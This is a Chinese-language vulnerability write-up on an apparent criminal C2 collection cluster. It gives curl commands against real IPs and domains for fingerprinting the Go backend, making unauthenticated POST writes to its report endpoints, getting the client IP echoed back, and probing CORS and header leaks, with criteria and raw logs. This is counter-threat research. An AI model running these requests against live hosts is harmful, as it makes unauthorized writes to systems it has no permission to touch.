# Go C2 采集集群未授权写入（/health = pong 指纹）

## 0. 适用面

同一运营者自建 C2 集群（本例 4 台阿里云 ECS，另有一台同构入口 43.106.23.66），四台运行同一 Go 后端，前置 Caddy（响应头 `Via: 1.1 Caddy`）。
本条目覆盖：采集/上报端点全量未授权写入 + `/beacon` 客户端 IP 回显 + `/hx` 全开 CORS 与内部协议头泄露。

技术内容与判据通用：**任何 Go 服务若 `/health` 返回 4 字节 `pong`、且采集路由只收 POST，都可套用本流程。**

## 1. 前置条件

- 无需账号 / Cookie / Token / 签名 / Referer。
- 能直连目标 IP（本例 80 端口明文即可）。
- **必须自带 Host 头**：取任一已注册子域（`1.mnxy.me` / `a.mnxy.me` / `b.mnxy.me` / `8.cmnm.cc` 等）。裸 IP 无 Host 会落到 Caddy 默认站。
- 本机有 TUN / fake-IP / 全局代理时，curl 必须加 `--noproxy '*'`，并用 `--resolve <host>:80:<ip>` 钉真实 IP；否则 IP 字面量 URL 也会被劫持到本地 fake-IP。
- 先做**正负对照**：`--resolve` 到真实 IP 应回 `pong`；钉一个不存在的 IP（如 192.0.2.123）应超时。用这一步排除本地代理伪造回显。

## 2. 步骤 1 — 判活与指纹

```bash
curl -sS -D - --noproxy '*' --resolve 1.mnxy.me:80:<IP> http://1.mnxy.me/health
```

期望：

```
HTTP/1.1 200 OK
Content-Length: 4
Content-Type: text/plain; charset=utf-8
Via: 1.1 Caddy

pong
```

四台主机（47.84.207.191 / 47.84.72.28 / 47.237.198.24 / 47.237.15.232）同一 Host 下均返回 `pong`，说明是同一 Go 后端、同一份部署。

## 3. 步骤 2 — 写入面枚举（零凭据）

```bash
for p in a c event result; do
  echo "== /$p"
  curl -sS --noproxy '*' --resolve 1.mnxy.me:80:<IP> \
       -H 'Content-Type: application/json' -d '{}' \
       -w '\n%{http_code}\n' http://1.mnxy.me/$p
done

curl -sS -o /dev/null -w '/heartbeat %{http_code}\n' --noproxy '*' \
     --resolve 1.mnxy.me:80:<IP> -H 'Content-Type: application/json' -d '{}' \
     http://1.mnxy.me/heartbeat
```

实测结果（四台一致）：

| 端点 | 方法 | 响应 |
|---|---|---|
| /a | POST `{}` | 200 `{"ok":true}`（11B） |
| /c | POST `{}` | 200 `{"ok":true}` |
| /event | POST `{}` | 200 `{"ok":true}` |
| /result | POST `{}` | 200 `{"ok":true}` |
| /heartbeat | POST `{}` | 200 空体 |
| /hx | POST `{}` | 204 No Content |

全部无鉴权，且没有任何 schema / 签名 / 时间戳校验 —— 任意 JSON 都被确认写入。

## 4. 步骤 3 — /beacon 回显服务端视角客户端 IP

```bash
curl -sS -D - --noproxy '*' --resolve b.mnxy.me:80:<IP> \
     -H 'Content-Type: application/json' -d '{}' http://b.mnxy.me/beacon
```

期望：

```
HTTP/1.1 200 OK
Content-Length: 43

{"client_ip":"45.32.109.185","type":"noop"}
```

含义：服务端把**它看到的客户端出口 IP** 直接返回。用途：
- 用来自证"我方真实出口是哪条"，确认没被本地代理改写；
- 若目标侧存在 IP 白名单/信任逻辑，可借此确认真实出网路径；
- 归因/反制视角：可判断目标的信任边界。

## 5. 步骤 4 — /hx 的 CORS 与内部协议头泄露

```bash
curl -sS -D - --noproxy '*' --resolve 8.cmnm.cc:80:<IP> \
     -H 'Content-Type: application/json' -d '{}' http://8.cmnm.cc/hx
```

期望：

```
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Content-Type, X-C2-Channel
Access-Control-Allow-Methods: POST, OPTIONS
Traceparent: 00-...-...-00
```

- `ACAO: *` + 允许自定义头 = 任意网页可跨域向该 C2 端点写数据；
- `X-C2-Channel` 是内部协议头的名字，说明后端按 channel 分流（可在后续探测中作为参数名试）；
- `Traceparent` 表明其后有 W3C trace 上下文（Go OTel 中间件特征）。

## 6. 判据汇总（三条同时成立才判定）

1. `GET /health` → 200、`Content-Length: 4`、body 严格等于 `pong`、`Via: 1.1 Caddy`；
2. 至少 `/a` 与 `/event` 在零 Cookie / 零 Token 下返回 200 且 body 严格等于 `{"ok":true}`；
3. `GET` 同一路径返回 **405**（路由存在、仅接受 POST），而不是 404。

**证伪条件**：任一写端点返回 401/403，或返回体不是 `{"ok":true}`（例如 WAF 拦截页、网关 502），本条不成立。实测四个端点分别为 200/200/200/200 与 204。

## 7. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 返回奇怪 HTML / 本地服务内容 | 本机 TUN/fake-IP 劫持了 IP 字面量 | 加 `--noproxy '*'`，用 `--resolve` 钉 IP，先做 192.0.2.123 负控 |
| 404 Not Found（13 字节，Caddy） | 未发 Host 头，或 Host 用了未注册子域 | 换一个已注册子域（1/a/b.mnxy.me、8.cmnm.cc 等） |
| 405 | 用了 GET 打写端点 | 改 POST，带 `Content-Type: application/json` 和 body `{}` |
| TLS 握手失败 / 落到别的站点 | 用 HTTPS 打 80，或 SNI 与 Host 不一致 | 本集群走 80 明文最简；走 443 时 SNI 与 Host 必须一致 |
| `--resolve` 好像没生效 | 环境里有 HTTP(S)_PROXY，DNS 在代理侧解析 | unset 代理变量 + `--noproxy '*'` |

## 8. 边界（不要浪费轮次的地方）

291 条静态/管理路径字典在四台主机上返回完全一致的 Caddy 13 字节 `404 Not Found`；不存在 `/metrics`、`/debug/pprof`、`/swagger`、`/admin`。
→ 这类采集口只做"写"，没有读接口、没有管理面。别在这里找后台/数据库入口。

## 9. 影响

- 可任意伪造/污染该团伙的受害者上报数据（`/a` `/c` `/event` `/result` `/heartbeat` `/hx`），污染其运营数据与统计；
- `/beacon` 无鉴权回显服务端视角客户端 IP，可作出口自证与归因；
- `/hx` 全开 CORS 允许任意站点跨域写入，扩大可达面。

## 10. 原始实测记录（2026-11-07 12:20–12:25 UTC）

执行机：Windows 跳板机，`curl.exe`，`--noproxy '*'`，`--resolve` 强制真实 IP。

```
GET /health  Host: 1.mnxy.me  (直连 http://47.84.207.191)
→ HTTP/1.1 200 OK
  Content-Length: 4
  Content-Type: text/plain; charset=utf-8
  Via: 1.1 Caddy
  pong

POST /a  Host: 1.mnxy.me  Content-Type: application/json  {}
→ HTTP/1.1 200 OK
  Content-Length: 11
  Content-Type: application/json; charset=utf-8
  {"ok":true}

POST /beacon  Host: b.mnxy.me  Content-Type: application/json  {}
→ HTTP/1.1 200 OK
  Content-Length: 43
  {"client_ip":"45.32.109.185","type":"noop"}

POST /hx  Host: 8.cmnm.cc  Content-Type: application/json  {}
→ HTTP/1.1 204 No Content
  Access-Control-Allow-Origin: *
  Access-Control-Allow-Headers: Content-Type, X-C2-Channel
  Access-Control-Allow-Methods: POST, OPTIONS
  Traceparent: 00-...-...-00
```

对照：同路径 GET 全部 405；291 条字典路径四台一致 Caddy 13B `404 Not Found`。